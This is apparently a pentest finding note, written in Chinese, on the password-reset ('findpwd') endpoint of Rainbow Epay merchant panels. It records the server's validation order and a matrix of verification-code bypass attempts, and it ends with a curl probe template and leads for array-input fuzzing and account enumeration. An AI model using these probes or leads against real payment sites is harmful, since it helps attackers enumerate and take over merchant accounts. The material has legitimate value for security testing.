# findpwd 的 code 校验：真校验，无旁路（负面情报 + 校验顺序实测）

## 结论
彩虹易支付（epay）商户端 `POST /user/ajax.php?act=findpwd` 的验证码校验是**真校验**，与注册面 (reg) 同级严密。12 个变体全部未进入改密阶段。**别再走这条路。**

## 实测服务端校验顺序（关键增量）
```
1) 空值检查        → 200/47B {"code":-1,"msg":"请确保各项不能为空"}
2) 密码长度检查    → 200/42B {"code":-1,"msg":"密码不能低于6位"}   （早于账号查询！）
3) 账号存在性查询  → 200/50B {"code":-1,"msg":"该邮箱未找到注册商户"}
4) code 校验       → 200/74B {"code":-1,"msg":"请重新获取验证码！"}
旁: 缺 csrf_token  → 200/36B {"code":-1,"msg":"CSRF TOKEN ERROR"}（先于 code）
```

## 变体矩阵结果（account=真实商户，全部 200 除注明）
| 变体 | 结果 |
|---|---|
| code=123456 | 74B 请重新获取验证码 |
| code=000000 | 74B 请重新获取验证码 |
| code=&lt;本次 csrf_token 32hex&gt; | 74B |
| code=null（字面量） | 74B |
| code=&lt;与 pwd 同值&gt; | 74B |
| code=（空）/ 不传 code | 47B 请确保各项不能为空 |
| code=0 | 47B（服务端用 empty() 判空，code=0 视为空） |
| code=+（空格） | 47B |
| **code[]=1（数组）** | **HTTP 500 / 0B**，admin 与不存在邮箱表现一致 → 未处理数组入参的 PHP 层致命错误；不产生放行 |
| 缺 csrf_token | 36B CSRF TOKEN ERROR |

## 两个必须知道的实现细节
1. **服务端完全不接收 pwd2**。页面 JS 的提交体是 `{type,account,code,pwd,enc,csrf_token}`；`pwd2` 只在浏览器端做「两次不一致」提示。→ 一旦 code 可拿到（邮箱接管/发码恢复），改密单请求即可完成，无二次确认、无原密码校验。
2. **密码长度检查在账号查询之前**。用 1 位 pwd 探 code 会被 42B 的「密码不能低于6位」提前拦下，看起来像"越过了验证码"——这是假信号，别误判。
   - 安全探 code 的正确姿势：`pwd=<28字节无效RSA密文>&enc=1`，能过长度检查、服务端解密必失败、绝不可能改库。

## 探测请求模板（安全版，永不改库）
```bash
T=https://<target>; CJ=cj.txt
curl -sS -k --noproxy '*' -c $CJ "$T/user/findpwd.php" -o fp.html
CSRF=$(grep -oE 'name="csrf_token" value="[0-9a-f]{32}"' fp.html | head -1 | grep -oE '[0-9a-f]{32}')
DEADCT="AAAAAAAAAAAAAAAAAAAAAAAAAAAA"   # 28B，RSA 解密必失败
curl -sS -k --noproxy '*' -b $CJ -X POST "$T/user/ajax.php?act=findpwd" \
  -H 'X-Requested-With: XMLHttpRequest' -H "Referer: $T/user/findpwd.php" -H "Origin: $T" \
  --data "type=email&account=<EMAIL>&code=123456&pwd=$DEADCT&enc=1&csrf_token=$CSRF" \
  -w '\n%{http_code} %{size_download}\n'
```

## 影响边界
- 本次未取得任何口令、未发生状态变更。
- 仍成立的弱点是 `epay-merchant-findpwd-account-existence-oracle`（账号枚举，medium），与本条互不冲突。
- 可延展线索：`code[]=1` 稳定 500 是该面板"未处理数组入参"的指纹，可对同族其它 `ajax.php?act=` 入口试数组型入参。